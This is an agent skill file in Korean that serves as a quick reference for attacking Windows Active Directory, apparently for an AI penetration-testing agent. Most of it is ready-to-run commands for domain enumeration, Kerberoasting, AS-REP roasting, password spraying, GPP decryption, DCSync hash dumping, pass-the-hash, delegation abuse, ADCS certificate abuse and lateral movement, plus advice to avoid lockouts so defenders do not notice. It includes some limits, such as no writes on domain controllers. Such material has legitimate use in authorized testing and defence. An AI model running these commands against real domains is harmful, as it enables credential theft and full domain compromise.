---
name: active-directory-attack
description: "대상에 Windows 도메인 환경이 존재하거나 도메인 계정을 확보했거나 내부망에서 SMB/WinRM에 접근 가능할 때 호출 — 도메인 열거, Kerberoast/AS-REP, 위임, ADCS, DCSync, BloodHound 경로 및 Exchange 공격 표면."
tags:
  cwe: [CWE-522, CWE-269, CWE-287]
  attack: [T1558.003, T1558.004, T1003.006, T1484, T1550.002]
  class: [active-directory, kerberos, domain, windows]
---
# 도메인 침투 빠른 참조

## 사전 준비

- 도메인 계정 하나(낮은 권한이라도) 또는 이미 장악한 호스트; DC 주소와 DNS 확인(`nltest /dsgetdc:domain`).
- 모든 hash/티켓은 **전문을 fact에 기록**(출처 호스트, 서비스, 만료 시간 포함).

## 열거(저소음 우선)

- 무자격 증명: `nxc smb <dc>`(버전/도메인 정보), `nxc ldap <dc> -u '' -p ''`(익명);
- 자격 증명 있음: `nxc smb <dc> -u user -p pass --users --groups --shares`;
- 도메인 정보: `net user /domain`, `net group "Domain Admins" /domain`, `Get-ADUser -Filter *`;
- BloodHound: SharpHound 수집(`-c All`) → Domain Admins까지 최단 경로 분석;
- 공유 열거: `nxc smb <host> -u user -p pass --shares`, SYSVOL/NETLOGON의 GPP 중점.

## 자격 증명 공격

| 기법 | 명령 | 설명 |
|---|---|---|
| Kerberoast | `impacket-GetUserSPNs dom/user:pass -dc-ip dc -request` | SPN 계정의 TGS 획득 → `hashcat -m 13100` |
| AS-REP | `impacket-GetNPUsers dom/ -usersfile users.txt -no-pass -format hashcat` | 사전 인증이 필요 없는 계정 → `hashcat -m 18200` |
| 비밀번호 스프레이 | `nxc smb <dc> -u users.txt -p 'Spring2026!' --continue-on-success` | 먼저 잠금 정책 확인, 2-3회로 제한 |
| GPP | `gpp-decrypt <cpassword>` | SYSVOL의 Groups.xml |
| DCSync | `impacket-secretsdump dom/admin:pass@dc` | 디렉터리 복제 권한 필요 |
| PtH | `impacket-wmiexec -hashes :<ntlm> user@host` | 평문 없을 때 횡적 이동 |

## 위임

- 비제약 위임: `impacket-findDelegation dom/user:pass -dc-ip dc`;
- 제약 위임 → S4U 악용 (`impacket-getST -spn cifs/host -impersonate administrator`);
- RBCD: `msDS-AllowedToActOnBehalfOfOtherIdentity`를 기록한 뒤 S4U 사용.

## ADCS(인증서 서비스)

- `certipy find -u user@dom -p pass -dc-ip dc -vulnerable`;
- ESC1: 템플릿이 요청자가 SAN을 지정하도록 허용 + 클라이언트 인증 → 관리자 인증서 요청;
- ESC8: HTTP 릴레이 → `certipy relay`;
- 인증서 획득: `certipy auth -pfx admin.pfx`로 TGT 교환.

## Exchange / 메일

- `/autodiscover/autodiscover.xml`, `/owa/`, `/ecp/`, `/mapi/` 핑거프린트;
- ProxyLogon/ProxyShell 계열 취약점은 **버전+동작** 이중 검증만 수행하고, 익스플로잇 체인을 직접 공격하지 않음;
- 사서함 열거는 OWA/EWS의 인증 차이를 이용(잠금 주의).

## 횡적 이동과 지속성(데모 수준)

- WinRM: `nxc winrm <host> -u user -p pass -x whoami`;
- SMB exec: `impacket-psexec/smbexec`;
- 지속성은 fact에 실행 가능함만 기록(예약 작업/서비스 등록), **실제 배포는 하지 않음**.

## 증거와 경계

- 각 경로 기록: 시작 호스트/계정 → 기법 → 최종 권한, 검토 가능한 체인 형성;
- 도메인 컨트롤러에서는 **어떤 쓰기 작업도 하지 않음**; DCSync는 필요한 계정 hash만 내보냄(최소 집합);
- 잠금이 발생하기 전에 중단(계정이 잠기면 상대가 눈치챌 수 있음), 의사결정을 위해 fact에 기록.
